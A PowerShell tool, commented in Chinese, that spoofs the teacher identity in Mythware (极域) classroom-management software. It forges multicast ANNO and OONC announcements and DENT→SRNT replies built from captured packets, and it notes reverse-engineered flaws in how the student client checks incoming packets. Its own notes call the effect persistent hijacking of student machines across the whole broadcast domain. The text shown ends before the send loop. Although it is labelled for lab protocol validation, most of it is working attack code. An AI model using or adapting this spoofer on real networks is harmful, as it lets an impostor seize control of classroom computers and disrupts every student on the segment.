<#
.SYNOPSIS
    极域(Mythware) 发现期「教师身份」冒充器：NT 组播 ANNO 抢占 + 可选 DENT→SRNT 代答。

.DESCRIPTION
    依据 captures/re-discovery.md 第四、五、六节的抓包事实：
      1. 教师用 72 字节 `ANNO` 向 225.2.2.1:5512 公告自己是谁：
         +0x00 标签、+0x08 角色（1=教师、0=学生）、+0x14 四字节 IPv4（网络序）。
      2. 学生把「教师 IP」当作可变会话状态（在 `MESS` 的 +0x0C 回显），
         这个值只可能来自组播公告，因此可以被一条更快、更频繁的假公告覆盖。
      3. 「在线学生表」由 `DENT`(40B) → `SRNT`(42B) 握手建立，同样只有陈述、没有认证。

    六种行为：
      A 公告  每 -IntervalMs 毫秒发一份 72 字节教师 ANNO，+0x14 = -AdvertiseIp。
      B 监听  同一个 socket 先 bind 再 join 组播组，收到的每一帧写进 CSV；
              命中「对方把我方当教师」的判据时在控制台打 [改挂] 行。
      C 代答  -DentReply 时另开 socket 绑 <BindIp>:4705，DENT → SRNT 回包并记账。
      D 只发  -NoListen：完全不 bind、不 join，只发包。任何机器上都能跑，
              观测交给 pktmon / 对端抓包（学生机上 5512 被 StudentMain 占着时用这个）。
      E 换口  -ListenPort <n>：监听端口可换，0 = 临时端口（只为拿收包统计，收不到组播）。
      F 双通道 -AlsoOonc：额外按 -OoncIntervalMs 发 44 字节 OONC 到 224.50.50.42:4705。

    行为 B 的 [改挂] 判据（两条，任一命中即打印）：
      * 收到 tag=ANNO 且 +0x08=0 —— 对方以「学生」角色在公告，说明它把我方当成了教师；
      * 收到 tag=MESS 且 +0x0C 等于本机冒充的 IP —— 对方把「教师是谁」存成了我方 IP。

    学生端收包行为（静态逆向，captures/re-discovery-spoof-static.md §5/§6/§9）：
      * 学生端 ANNO 处理函数在 0x417470 / 0x417610，收包 socket 绑的是 **0.0.0.0:5512**。
      * 收包后只做「源 IP == 自己 或 0 → 丢弃」的自过滤（0x41581A / 0x41747B），
        **不看目的地址** —— 因此把同一份 72 字节 ANNO 单播投到 <学生>:5512，
        与组播送达等效，而且不会污染整个广播域（这就是 -UnicastTarget 的依据）。
      * 也不校验 +0x18..+0x44 那一串疑似句柄字段（模板里照抄即可）。
      * +0x04 版本必须等于 endpoint+0x9C（实测 = 1）；tag 必须 == 0x4F4E4E41（'ANNO'）。
      * 结论：-AdvertiseIp 可以是任意 IPv4（不必是本机网段内的），脚本不做任何纠正。

    端口现实（2026-12-06 实测，务必知悉）：
      学生机上 StudentMain 同时占用 UDP 5512 与 4705，教师机上 TeacherMain 同理。
      因此「bind 0.0.0.0:5512」在真正的学生机上默认会 WSAEADDRINUSE —— 这不再算致命错误：
      给了 -ReuseAddr 就先设 SO_REUSEADDR 再 bind；仍失败就打印 BIND-FAILED 并降级为只发，
      exit code 仍是 0，CSV 的 Note 里写明 listen=degraded。要彻底避开就加 -NoListen。

    风险（务必知悉）：
      * 这是「持续挟持」而不是测量：学生一旦改挂，恢复要靠它自己重新发现，
        实测环境里往往需要重启 StudentMain。
      * 组播公告覆盖整个广播域，不只目标学生。
      * -DentReply 需要独占 UDP 4705；学生机上 StudentMain 自己就绑着 4705，
        两者共存会绑定失败。本脚本按非致命处理：中文提示后继续只做公告。
      * -ReuseAddr 成功抢到 5512 时，报文分发由 Windows 决定（后绑者可能收走单播），
        StudentMain 那边的收包会受影响 —— 这是「抢端口」的固有代价，不是 bug。

.PARAMETER AdvertiseIp
    冒充成哪个 IP 写进 ANNO +0x14。默认自动取本机主 IPv4（UDP connect 选路结果，不发包）。

.PARAMETER Group
    组播组，默认 225.2.2.1（教师 ANNO 的实测目的地）。

.PARAMETER Port
    组播端口，默认 5512。

.PARAMETER IntervalMs
    公告间隔毫秒，默认 250（实测教师约 2.6 次/秒 ≈ 385 ms，250 ms 更快，抢占更稳）。

.PARAMETER Seconds
    运行时长秒，默认 60，硬上限 300（超过按 300 执行）。

.PARAMETER BindIp
    绑定地址，默认 0.0.0.0（-DentReply 的 4705 也用它）。

.PARAMETER DentReply
    开启 DENT → SRNT 应答。

.PARAMETER NoListen
    只发包：完全不 bind、不 join 组播，也就不做收包统计与 [改挂] 判定。
    学生机上 5512 被 StudentMain 占着时用这个，任何机器都跑得起来。

.PARAMETER ListenPort
    监听端口，默认 -1 = 跟随 -Port（5512）。给 0 = 绑临时端口（拿得到收包统计，
    但收不到 225.2.2.1:5512 的组播）；给别的值同理，只用于避开被占的端口。

.PARAMETER ReuseAddr
    bind 前设置 SO_REUSEADDR，并保持「先 bind 后 join」。用于在被 StudentMain/TeacherMain
    占着 5512 的机器上抢一个可用的绑定。

.PARAMETER AlsoOonc
    额外向 224.50.50.42:4705 周期发送 44 字节 OONC（心跳式教师 IP 公告），
    +0x1C 换成 -AdvertiseIp。

.PARAMETER OoncIntervalMs
    OONC 的发送间隔毫秒，默认 250。

.PARAMETER Probe
    只做本地能力探测并打印（bind 5512 的两种模式、bind 4705、join 组播、本机 IPv4、
    默认 AdvertiseIp 等），不发包、不建日志、不建 socket 以外的东西。

.PARAMETER DryRun
    只打印参数与将要发送的 72 字节 hex；不建 socket、不发包、不建日志目录。

.PARAMETER LogPath
    CSV 日志路径，默认 .\discovery_spoof_logs\<yyyyMMdd-HHmmss>.csv（目录自建）。

.PARAMETER SelfTest
    用固定 AdvertiseIp=192.168.100.108 构造 ANNO / SRNT / OONC，与抓包原文逐字节比对。
    一致 exit 0；不一致打印首个差异字节并 exit 1。

.EXAMPLE
    .\discovery_spoof.ps1 -SelfTest

.EXAMPLE
    .\discovery_spoof.ps1 -Probe

.EXAMPLE
    .\discovery_spoof.ps1 -DryRun -AdvertiseIp 192.168.100.222

.EXAMPLE
    # 学生机上最稳的跑法：只发不听，绕开 5512 被 StudentMain 占用
    .\discovery_spoof.ps1 -NoListen -AdvertiseIp 192.168.100.222 -Seconds 120

.EXAMPLE
    # 想抢 5512 的绑定（可能影响同机 StudentMain 收包），并同时发 OONC
    .\discovery_spoof.ps1 -ReuseAddr -AlsoOonc -AdvertiseIp 192.168.100.222 -Seconds 120

.EXAMPLE
    .\discovery_spoof.ps1 -AdvertiseIp 192.168.100.222 -Seconds 120 -DentReply

.NOTES
    仅用于自有实验室（教师 192.168.100.108 / 学生 .165 /.198）的协议验证。
    纯 Windows PowerShell 5.1 自带能力：不依赖 Python、不写注册表/计划任务/服务。
#>
[CmdletBinding()]
param(
    [string]$AdvertiseIp = '',
    [string]$Group       = '225.2.2.1',
    [int]$Port           = 5512,
    [int]$IntervalMs     = 250,
    [int]$Seconds        = 60,
    [string]$BindIp      = '0.0.0.0',
    [switch]$DentReply,

    # 只发不听：不 bind、不 join。学生机上 5512 被 StudentMain 占着时的首选。
    [switch]$NoListen,
    # 监听端口：-1 = 跟随 -Port；0 = 临时端口；其它值 = 指定端口。
    [int]$ListenPort     = -1,
    # bind 前设置 SO_REUSEADDR（先 bind 后 join），用来抢被占用的 5512。
    [switch]$ReuseAddr,
    # 额外发 OONC 到 224.50.50.42:4705。
    [switch]$AlsoOonc,
    [int]$OoncIntervalMs = 250,
    # 只做本地能力探测。
    [switch]$Probe,

    [switch]$DryRun,
    [string]$LogPath     = '',
    [switch]$SelfTest,

    # 仅调试/自检用：把 DENT 的回包改发到「DENT 的源端口」而不是固定的 4705。
    # 真实教师是发往 <学生IP>:4705（captures/re-discovery.md §6.3），默认保持真实行为。
    [switch]$DentReplyToSourcePort
)

$ErrorActionPreference = 'Stop'

# ================================================================ 小工具

function Convert-HexToBytes {
    param([string]$Hex)
    $h = ($Hex -replace '[^0-9a-fA-F]', '')
    if ($h.Length % 2 -ne 0) { throw "hex 字符串长度不是偶数：$Hex" }
    $n = [int]($h.Length / 2)
    $b = New-Object byte[] $n
    for ($i = 0; $i -lt $n; $i++) { $b[$i] = [Convert]::ToByte($h.Substring($i * 2, 2), 16) }
    return ,$b
}

function ConvertTo-HexString {
    param([byte[]]$Bytes)
    if ($null -eq $Bytes) { return '' }
    $sb = New-Object System.Text.StringBuilder
    foreach ($b in $Bytes) { [void]$sb.Append($b.ToString('x2')) }
    return $sb.ToString()
}

# 取报文里某一段的十六进制（按报文字节顺序，不做小端转值）
function Get-FieldHex {
    param([byte[]]$Bytes, [int]$Offset, [int]$Length)
    if ($null -eq $Bytes) { return '' }
    if ($Bytes.Length -lt ($Offset + $Length)) { return '' }
    $tmp = New-Object byte[] $Length
    [Array]::Copy($Bytes, $Offset, $tmp, 0, $Length)
    return (ConvertTo-HexString $tmp)
}

function Format-HexDump {
    param([byte[]]$Bytes)
    $lines = @()
    for ($off = 0; $off -lt $Bytes.Length; $off += 16) {
        $cnt = [Math]::Min(16, $Bytes.Length - $off)
        $parts = @()
        for ($i = 0; $i -lt $cnt; $i++) { $parts += $Bytes[$off + $i].ToString('x2') }
        $lines += ('{0:x4}  {1}' -f $off, ($parts -join ' '))
    }
    return $lines
}

function ConvertTo-Ipv4Bytes {
    param([string]$Ip)
    $a = [System.Net.IPAddress]::Parse($Ip.Trim())
    if ($a.AddressFamily -ne [System.Net.Sockets.AddressFamily]::InterNetwork) { throw "只支持 IPv4：$Ip" }
    return ,$a.GetAddressBytes()
}

# 自动判定本机主 IPv4：先用一次 UDP connect 让内核选出口接口（UDP connect 不发任何报文），
# 失败再退回主机名解析。
function Get-PrimaryIpv4 {
    param([string]$ProbeHost = '225.2.2.1', [int]$ProbePort = 5512)

    try {
        $sock = [System.Net.Sockets.Socket]::new(
            [System.Net.Sockets.AddressFamily]::InterNetwork,
            [System.Net.Sockets.SocketType]::Dgram,
            [System.Net.Sockets.ProtocolType]::Udp)
        try {
            $sock.Connect([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($ProbeHost), $ProbePort))
            $lep = $sock.LocalEndPoint
            if ($null -ne $lep -and $null -ne $lep.Address) {
                $a = $lep.Address
                if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork -and
                    -not [System.Net.IPAddress]::IsLoopback($a) -and
                    -not $a.Equals([System.Net.IPAddress]::Any)) {
                    return $a.ToString()
                }
            }
        } finally { $sock.Close() }
    } catch { }

    try {
        foreach ($a in [System.Net.Dns]::GetHostAddresses([System.Net.Dns]::GetHostName())) {
            if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork -and
                -not [System.Net.IPAddress]::IsLoopback($a)) {
                return $a.ToString()
            }
        }
    } catch { }

    throw '无法自动判定本机 IPv4，请显式指定 -AdvertiseIp'
}

function ConvertTo-CsvField {
    param([string]$s)
    if ($null -eq $s) { return '' }
    if ($s -match '[",\r\n]') { return '"' + ($s -replace '"', '""') + '"' }
    return $s
}

# 读上面某一段（+0x08 / +0x0C / +0x14 / +0x20）时，按报文实际长度留空
function Write-LogRow {
    param(
        [string]$Kind,
        [string]$Src,
        [string]$Dst,
        [byte[]]$Bytes,
        [string]$Note
    )
    if ($null -eq $script:LogWriter) { return }
    $len = 0
    if ($null -ne $Bytes) { $len = $Bytes.Length }
    $tag = ''
    if ($null -ne $Bytes -and $Bytes.Length -ge 4) { $tag = [System.Text.Encoding]::ASCII.GetString($Bytes, 0, 4) }

    $cells = @(
        (Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'),
        $Kind,
        $Src,
        $Dst,
        $len.ToString(),
        $tag,
        (Get-FieldHex $Bytes 0x08 4),
        (Get-FieldHex $Bytes 0x0C 4),
        (Get-FieldHex $Bytes 0x14 4),
        (Get-FieldHex $Bytes 0x20 4),
        $Note
    )
    $line = (($cells | ForEach-Object { ConvertTo-CsvField $_ }) -join ',')
    try { $script:LogWriter.WriteLine($line) } catch { }
}

function New-AnnoPacket {
    param([byte[]]$AdvertiseIpBytes)
    if ($AdvertiseIpBytes.Length -ne 4) { throw 'AdvertiseIp 必须是 4 字节 IPv4' }
    $pkt = New-Object byte[] $script:ANNO_LEN
    [Array]::Copy($script:ANNO_TEMPLATE, 0, $pkt, 0, $script:ANNO_LEN)
    [Array]::Copy($AdvertiseIpBytes, 0, $pkt, 0x14, 4)   # 唯一随动字段：教师 IP
    return ,$pkt
}

function New-OoncPacket {
    param([byte[]]$AdvertiseIpBytes)
    if ($AdvertiseIpBytes.Length -ne 4) { throw 'AdvertiseIp 必须是 4 字节 IPv4' }
    $pkt = New-Object byte[] $script:OONC_LEN
    [Array]::Copy($script:OONC_TEMPLATE, 0, $pkt, 0, $script:OONC_LEN)
    [Array]::Copy($AdvertiseIpBytes, 0, $pkt, 0x1C, 4)   # +0x1C = 教师 IP
    return ,$pkt
}

function New-SrntPacket {
    param([byte[]]$Guid, [byte[]]$CounterBytes)
    $pkt = New-Object byte[] $script:SRNT_LEN
    [Array]::Copy($script:SRNT_TEMPLATE, 0, $pkt, 0, $script:SRNT_LEN)
    if ($null -ne $Guid -and $Guid.Length -eq 16) { [Array]::Copy($Guid, 0, $pkt, 0x0C, 16) }
    if ($null -ne $CounterBytes -and $CounterBytes.Length -eq 4) { [Array]::Copy($CounterBytes, 0, $pkt, 0x1C, 4) }
    return ,$pkt
}

function Show-FirstDiff {
    param([string]$Mine, [string]$Ref, [string]$Label)
    $n = [int]([Math]::Min($Mine.Length, $Ref.Length) / 2)
    for ($i = 0; $i -lt $n; $i++) {
        $m = $Mine.Substring($i * 2, 2)
        $r = $Ref.Substring($i * 2, 2)
        if ($m -ne $r) {
            Write-Host ("[FAIL] {0} 首个差异在字节 0x{1:X2} (offset {1})：mine={2} ref={3}" -f $Label, $i, $m, $r) -ForegroundColor Red
            return
        }
    }
    if ($Mine.Length -ne $Ref.Length) {
        Write-Host ("[FAIL] {0} 长度不同：mine={1} 字节 ref={2} 字节" -f $Label, ($Mine.Length / 2), ($Ref.Length / 2)) -ForegroundColor Red
        return
    }
    Write-Host ("[FAIL] {0} 内容相同但被判为不一致（内部错误）" -f $Label) -ForegroundColor Red
}

function Write-Suspect {
    param([string]$Src, [string]$Tag, [int]$Len, [string]$Hex08, [string]$Hex14, [string]$Why)
    Write-Host ("[改挂] {0}  {1,-22} {2} {3,3}B  Off08={4} Off14={5}  {6}" -f (Get-Date -Format 'HH:mm:ss.fff'), $Src, $Tag, $Len, $Hex08, $Hex14, $Why) -ForegroundColor Magenta
}

# ---- 探测用：试 bind / 试 join / 查端口占用 / 列本机 IPv4 -------------------------

function Test-UdpBind {
    param([string]$Ip, [int]$Port, [bool]$Reuse)
    $s = [System.Net.Sockets.UdpClient]::new()
    try {
        if ($Reuse) {
            $s.Client.SetSocketOption([System.Net.Sockets.SocketOptionLevel]::Socket, [System.Net.Sockets.SocketOptionName]::ReuseAddress, $true)
        }
        $s.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($Ip), $Port))
        return @{ Ok = $true; Msg = 'OK' }
    } catch {
        return @{ Ok = $false; Msg = $_.Exception.Message }
    } finally {
        try { $s.Close() } catch { }
    }
}

function Test-MulticastJoin {
    param([string]$Group)
    $s = [System.Net.Sockets.UdpClient]::new()
    try {
        # 绑临时端口即可验证「能不能发出 IGMP 加入」，不用占 5512
        $s.Client.Bind([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0))
        $s.JoinMulticastGroup([System.Net.IPAddress]::Parse($Group))
        return @{ Ok = $true; Msg = 'OK' }
    } catch {
        return @{ Ok = $false; Msg = $_.Exception.Message }
    } finally {
        try { $s.Close() } catch { }
    }
}

function Get-UdpPortOwner {
    param([int]$Port)
    # ① NetTCPIP 模块：注意 -LocalPort 查不到会抛「找不到对象」，所以先全量再筛
    try {
        $eps = @(Get-NetUDPEndpoint -ErrorAction Stop | Where-Object { $_.LocalPort -eq $Port })
        if ($eps.Count -eq 0) { return '无' }
        $outs = @()
        foreach ($e in $eps) {
            $procId = $e.OwningProcess
            $nm = '?'
            try { $nm = (Get-Process -Id $procId -ErrorAction Stop).ProcessName } catch { }
            $outs += ('{0}(pid {1}) @{2}' -f $nm, $procId, $e.LocalAddress)
        }
        return ($outs -join '; ')
    } catch { }

    # ② netstat 兜底（NetTCPIP 模块不可用时）
    try {
        $pat = ':' + $Port + '\s'
        $lines = @(netstat -ano -p UDP 2>$null | Select-String -Pattern $pat)
        if ($lines.Count -eq 0) { return '无' }
        $outs = @()
        foreach ($l in $lines) {
            $t = @($l.ToString().Trim() -split '\s+')
            if ($t.Count -ge 4) {
                $procId = $t[$t.Count - 1]
                $nm = '?'
                try { $nm = (Get-Process -Id ([int]$procId) -ErrorAction Stop).ProcessName } catch { }
                $outs += ('{0}(pid {1}) @{2}' -f $nm, $procId, $t[1])
            }
        }
        return ($outs -join '; ')
    } catch { }

    return '(查询失败：NetTCPIP 与 netstat 都不可用)'
}

function Get-LocalIpv4List {
    $list = @()
    try {
        foreach ($a in [System.Net.Dns]::GetHostAddresses([System.Net.Dns]::GetHostName())) {
            if ($a.AddressFamily -eq [System.Net.Sockets.AddressFamily]::InterNetwork) { $list += $a.ToString() }
        }
    } catch { }
    try {
        foreach ($na in @(Get-NetIPAddress -AddressFamily IPv4 -ErrorAction Stop)) { $list += $na.IPAddress }
    } catch { }
    return @($list | Where-Object { $_ -ne '127.0.0.1' } | Select-Object -Unique)
}

# ================================================================ 常量与模板

$script:ANNO_LEN  = 72
$script:SRNT_LEN  = 42
$script:DENT_LEN  = 40
$script:OONC_LEN  = 44
$script:DENT_PORT = 4705

# 教师 ANNO 72 字节抓包原文（captures/re-discovery.md §4.1，+0x14 = 192.168.100.108）
$script:REF_ANNO_HEX = '414e4e4f01000000010000000000000000000000c0a8646c685e1900000000000000000001000000f85c1900747a2206ca010d009c5c1900d05e190076f07b6f03000080ec145500'

# SRNT 42 字节抓包原文（§6.3，GUID=aa3a8dbe…、计数 0x1097）
$script:REF_SRNT_HEX = '53524e54000001000e000000aa3a8dbe2b906645908ea29526218540971000000100000000000000871b'

# OONC 44 字节抓包原文（§5.2，+0x1C = 192.168.100.108；同一 GUID 与同期 CANC 相同）
$script:REF_OONC_HEX = '4f4f4e430000010010000000196d6af9295bb946ab958a143ecddc26c0a8646c0100000001000000841b0000'

$script:ANNO_TEMPLATE = Convert-HexToBytes $script:REF_ANNO_HEX
$script:SRNT_TEMPLATE = Convert-HexToBytes $script:REF_SRNT_HEX
$script:OONC_TEMPLATE = Convert-HexToBytes $script:REF_OONC_HEX

if ($script:ANNO_TEMPLATE.Length -ne $script:ANNO_LEN) { throw "内部错误：ANNO 模板 $($script:ANNO_TEMPLATE.Length) 字节，应为 72" }
if ($script:SRNT_TEMPLATE.Length -ne $script:SRNT_LEN) { throw "内部错误：SRNT 模板 $($script:SRNT_TEMPLATE.Length) 字节，应为 42" }
if ($script:OONC_TEMPLATE.Length -ne $script:OONC_LEN) { throw "内部错误：OONC 模板 $($script:OONC_TEMPLATE.Length) 字节，应为 44" }

# 把 SRNT 模板里的 GUID(+0x0C,16) 与计数(+0x1C,4) 清零，变成待填充模板
for ($i = 0; $i -lt 16; $i++) { $script:SRNT_TEMPLATE[0x0C + $i] = 0 }
for ($i = 0; $i -lt  4; $i++) { $script:SRNT_TEMPLATE[0x1C + $i] = 0 }

$script:LogWriter = $null

# ================================================================ 自检

if ($SelfTest) {
    $testIp = '192.168.100.108'
    $ok = $true

    # --- ANNO
    $anno = New-AnnoPacket (ConvertTo-Ipv4Bytes $testIp)
    $mine = ConvertTo-HexString $anno
    $ref  = $script:REF_ANNO_HEX.ToLower()
    Write-Host ("[info] ANNO 自检：AdvertiseIp={0}，构造 {1} 字节" -f $testIp, $anno.Length)
    if ($mine -eq $ref) {
        Write-Host '[ok] ANNO 与抓包原文逐字节一致' -ForegroundColor Green
        Write-Host ("ANNO-HEX={0}" -f $mine)
    } else {
        $ok = $false
        Show-FirstDiff -Mine $mine -Ref $ref -Label 'ANNO'
    }

    # --- SRNT（同 GUID、计数 0x1097）
    $guid = Convert-HexToBytes 'aa3a8dbe2b906645908ea29526218540'
    $cnt  = Convert-HexToBytes '97100000'
    $srnt = New-SrntPacket -Guid $guid -CounterBytes $cnt
    $mine2 = ConvertTo-HexString $srnt
    $ref2  = $script:REF_SRNT_HEX.ToLower()
    Write-Host ("[info] SRNT 自检：构造 {0} 字节" -f $srnt.Length)
    if ($mine2 -eq $ref2) {
        Write-Host '[ok] SRNT 与抓包原文逐字节一致' -ForegroundColor Green
        Write-Host ("SRNT-HEX={0}" -f $mine2)
    } else {
        $ok = $false
        Show-FirstDiff -Mine $mine2 -Ref $ref2 -Label 'SRNT'
    }

    # --- OONC（+0x1C 换成同一个 AdvertiseIp）
    $oonc = New-OoncPacket (ConvertTo-Ipv4Bytes $testIp)
    $mine3 = ConvertTo-HexString $oonc
    $ref3  = $script:REF_OONC_HEX.ToLower()
    Write-Host ("[info] OONC 自检：构造 {0} 字节" -f $oonc.Length)
    if ($mine3 -eq $ref3) {
        Write-Host '[ok] OONC 与抓包原文逐字节一致' -ForegroundColor Green
        Write-Host ("OONC-HEX={0}" -f $mine3)
    } else {
        $ok = $false
        Show-FirstDiff -Mine $mine3 -Ref $ref3 -Label 'OONC'
    }

    if ($ok) {
        Write-Host 'SELFTEST=PASS'
        exit 0
    }
    Write-Host 'SELFTEST=FAIL'
    exit 1
}

# ================================================================ 能力探测

if ($Probe) {
    Write-Host '========== 本地能力探测（-Probe：不发包、不建日志） ==========' -ForegroundColor Cyan
    Write-Host ("[probe] 组播组/端口      : {0}:{1}    OONC 目标: 224.50.50.42:4705" -f $Group, $Port)

    $ipList = @(Get-LocalIpv4List)
    Write-Host ("[probe] 本机 IPv4 列表    : {0}" -f ($(if ($ipList.Count -gt 0) { $ipList -join ', ' } else { '(未枚举到)' })))

    $probeAdv = $AdvertiseIp
    if ([string]::IsNullOrWhiteSpace($probeAdv)) {
        try { $probeAdv = Get-PrimaryIpv4 -ProbeHost $Group -ProbePort $Port } catch { $probeAdv = '' }
    }
    if ($probeAdv) { Write-Host ("[probe] 默认 AdvertiseIp  : {0}" -f $probeAdv) }
    else { Write-Host '[probe] 默认 AdvertiseIp   : (自动判定失败，请显式给 -AdvertiseIp)' }

    $b1 = Test-UdpBind -Ip '0.0.0.0' -Port $Port -Reuse $false
    $b2 = Test-UdpBind -Ip '0.0.0.0' -Port $Port -Reuse $true
    $b3 = Test-UdpBind -Ip '0.0.0.0' -Port $script:DENT_PORT -Reuse $false
    $j1 = Test-MulticastJoin -Group $Group

    Write-Host ''
    Write-Host ("[probe] bind 0.0.0.0:{0} (ReuseAddr=off) : {1}" -f $Port, $b1.Msg)
    Write-Host ("[probe] bind 0.0.0.0:{0} (ReuseAddr=on)  : {1}" -f $Port, $b2.Msg)
    Write-Host ("[probe] bind 0.0.0.0:{0}                : {1}" -f $script:DENT_PORT, $b3.Msg)
    Write-Host ("[probe] join {0}（临时端口）      : {1}" -f $Group, $j1.Msg)
    Write-Host ''
    Write-Host ("[probe] 占用 {0} 的进程   : {1}" -f $Port, (Get-UdpPortOwner $Port))
    Write-Host ("[probe] 占用 {0} 的进程   : {1}" -f $script:DENT_PORT, (Get-UdpPortOwner $script:DENT_PORT))

    $s1 = 'FAIL'; if ($b1.Ok) { $s1 = 'OK' }
    $s2 = 'FAIL'; if ($b2.Ok) { $s2 = 'OK' }
    $s3 = 'FAIL'; if ($b3.Ok) { $s3 = 'OK' }
    $s4 = 'FAIL'; if ($j1.Ok) { $s4 = 'OK' }

    Write-Host ''
    Write-Host ("PROBE-BIND-PORT-NOREUSE={0}" -f $s1)
    Write-Host ("PROBE-BIND-PORT-REUSE={0}" -f $s2)
    Write-Host ("PROBE-BIND-4705={0}" -f $s3)
    Write-Host ("PROBE-JOIN={0}" -f $s4)

    Write-Host ''
    if ($b1.Ok) {
        Write-Host '[probe] 结论：5512 空闲，默认模式（bind + join）即可跑。' -ForegroundColor Green
    } elseif ($b2.Ok) {
        Write-Host '[probe] 结论：5512 已被占用，但 ReuseAddr 能抢到绑定 —— 用 -ReuseAddr（会与占用者分抢单播）。' -ForegroundColor Yellow
    } else {
        Write-Host '[probe] 结论：5512 抢不到 —— 请用 -NoListen（只发）或 -ListenPort 0（只拿统计）。' -ForegroundColor Yellow
    }
    if (-not $b3.Ok) {
        Write-Host '[probe] 备注：4705 抢不到，-DentReply 将自动降级为只公告（非致命）。' -ForegroundColor Yellow
    }
    Write-Host 'PROBE-DONE'
    exit 0
}

# ================================================================ 参数归一化

if ($Port -lt 1 -or $Port -gt 65535) { throw "端口越界：$Port" }
if ($IntervalMs -lt 10) { Write-Host ("[warn] -IntervalMs {0} 太小，按 10 执行" -f $IntervalMs) -ForegroundColor Yellow; $IntervalMs = 10 }

# 监听端口：-1 = 跟随 -Port；0 = 临时端口
if ($ListenPort -lt 0) { $ListenPort = $Port }
if ($ListenPort -gt 65535) { throw "监听端口越界：$ListenPort" }
if ($OoncIntervalMs -lt 10) { Write-Host ("[warn] -OoncIntervalMs {0} 太小，按 10 执行" -f $OoncIntervalMs) -ForegroundColor Yellow; $OoncIntervalMs = 10 }

# -NoListen 与 -DentReply 都要 bind，互相冲突：只发模式优先
$dentEnabled = [bool]$DentReply
if ($NoListen -and $dentEnabled) {
    Write-Host '[warn] -NoListen 与 -DentReply 冲突（都要求 bind），已忽略 -DentReply，只发包' -ForegroundColor Yellow
    $dentEnabled = $false
}
if ($Seconds -lt 1) { $Seconds = 1 }
if ($Seconds -gt 300) {
    Write-Host ("[warn] -Seconds {0} 超过硬上限 300，按 300 执行" -f $Seconds) -ForegroundColor Yellow
    $Seconds = 300
}

if ([string]::IsNullOrWhiteSpace($AdvertiseIp)) {
    $AdvertiseIp = Get-PrimaryIpv4 -ProbeHost $Group -ProbePort $Port
    Write-Host ("[info] 未给 -AdvertiseIp，自动取本机主 IPv4：{0}" -f $AdvertiseIp)
}

$advBytes = ConvertTo-Ipv4Bytes $AdvertiseIp
$advIp    = [System.Net.IPAddress]::new($advBytes)
$advText  = $advIp.ToString()
$advHex   = Get-FieldHex $advBytes 0 4
$anno     = New-AnnoPacket $advBytes
$estCount = [int][Math]::Floor($Seconds * 1000.0 / $IntervalMs)

$ooncText = '关'
$ooncPkt  = $null
if ($AlsoOonc) {
    $ooncText = ('开（224.50.50.42:4705，每 {0} ms 一份 44 字节）' -f $OoncIntervalMs)
    $ooncPkt  = New-OoncPacket $advBytes
}

# 报文真正的源地址（用于日志显示）：绑了具体地址就用它，绑 0.0.0.0 就问到组播地址的出口选路结果
$effectiveSrcIp = $BindIp
if ($BindIp -eq '0.0.0.0') {
    try { $effectiveSrcIp = Get-PrimaryIpv4 -ProbeHost $Group -ProbePort $Port } catch { $effectiveSrcIp = '0.0.0.0' }
}

if ([string]::IsNullOrWhiteSpace($LogPath)) {
    $stamp  = Get-Date -Format 'yyyyMMdd-HHmmss'
    $logDir = Join-Path (Get-Location).Path 'discovery_spoof_logs'
    $LogPath = Join-Path $logDir ('{0}.csv' -f $stamp)
}

# ================================================================ 干跑

if ($DryRun) {
    $dentText = '关'
    if ($dentEnabled) { $dentText = ('开（绑定 {0}:4705，回 SRNT → <学生IP>:4705）' -f $BindIp) }

    if ($NoListen) {
        $listenText = '只发（-NoListen：不 bind、不 join）'
    } elseif ($ListenPort -eq 0) {
        $listenText = ('{0}:0（临时端口）' -f $BindIp)
    } else {
        $listenText = ('{0}:{1}' -f $BindIp, $ListenPort)
        if ($ReuseAddr) { $listenText += '（先设 SO_REUSEADDR 再 bind）' }
    }

    Write-Host '========== DryRun：不建 socket、不发包、不建日志目录 ==========' -ForegroundColor Cyan
    Write-Host ("[info] AdvertiseIp  = {0}  ({1})" -f $advText, $advHex)
    Write-Host ("[info] 组播目标     = {0}:{1}" -f $Group, $Port)
    Write-Host ("[info] 发送间隔     = {0} ms（约 {1:N1} 次/秒）" -f $IntervalMs, (1000.0 / $IntervalMs))
    Write-Host ("[info] 持续时长     = {0} s（硬上限 300），预计发 {1} 份" -f $Seconds, $estCount)
    Write-Host ("[info] 监听         = {0}" -f $listenText)
    Write-Host ("[info] OONC 通道    = {0}" -f $ooncText)
    Write-Host ("[info] DENT 应答    = {0}" -f $dentText)
    Write-Host ("[info] 日志路径     = {0}（干跑不创建）" -f $LogPath)
    Write-Host ''
    Write-Host ("[info] 将发送的 72 字节 ANNO：")
    foreach ($l in (Format-HexDump $anno)) { Write-Host ('  ' + $l) }
    if ($AlsoOonc) {
        Write-Host ''
        Write-Host ("[info] 将发送的 44 字节 OONC：")
        foreach ($l in (Format-HexDump (New-OoncPacket $advBytes))) { Write-Host ('  ' + $l) }
        Write-Host ("OONC-HEX={0}" -f (ConvertTo-HexString (New-OoncPacket $advBytes)))
    }
    Write-Host ''
    Write-Host ("ANNO-HEX={0}" -f (ConvertTo-HexString $anno))
    Write-Host '[ok] 干跑完成，未发送任何报文' -ForegroundColor Green
    exit 0
}

# ================================================================ 实跑

$dentText = '关'
if ($dentEnabled) { $dentText = ('开（{0}:4705 → SRNT）' -f $BindIp) }

if ($NoListen) { $listenText = '只发（-NoListen）' }
elseif ($ListenPort -eq 0) { $listenText = ('{0}:0 临时端口' -f $BindIp) }
else { $listenText = ('{0}:{1}' -f $BindIp, $ListenPort) }

$reuseText = '关'
if ($ReuseAddr) { $reuseText = '开' }

Write-Host ''
Write-Host '============ 极域发现期教师身份冒充（实验室环境） ============' -ForegroundColor Cyan
Write-Host ("[info] AdvertiseIp = {0}  ->  组播 {1}:{2}" -f $advText, $Group, $Port)
Write-Host ("[info] 间隔 {0} ms（约 {1:N1} 次/秒），时长 {2} s" -f $IntervalMs, (1000.0 / $IntervalMs), $Seconds)
Write-Host ("[info] 监听 = {0}，ReuseAddr = {1}" -f $listenText, $reuseText)
Write-Host ("[info] OONC = {0}" -f $ooncText)
Write-Host ("[info] DENT 应答 = {0}" -f $dentText)
Write-Host ("[info] 日志 = {0}" -f $LogPath)
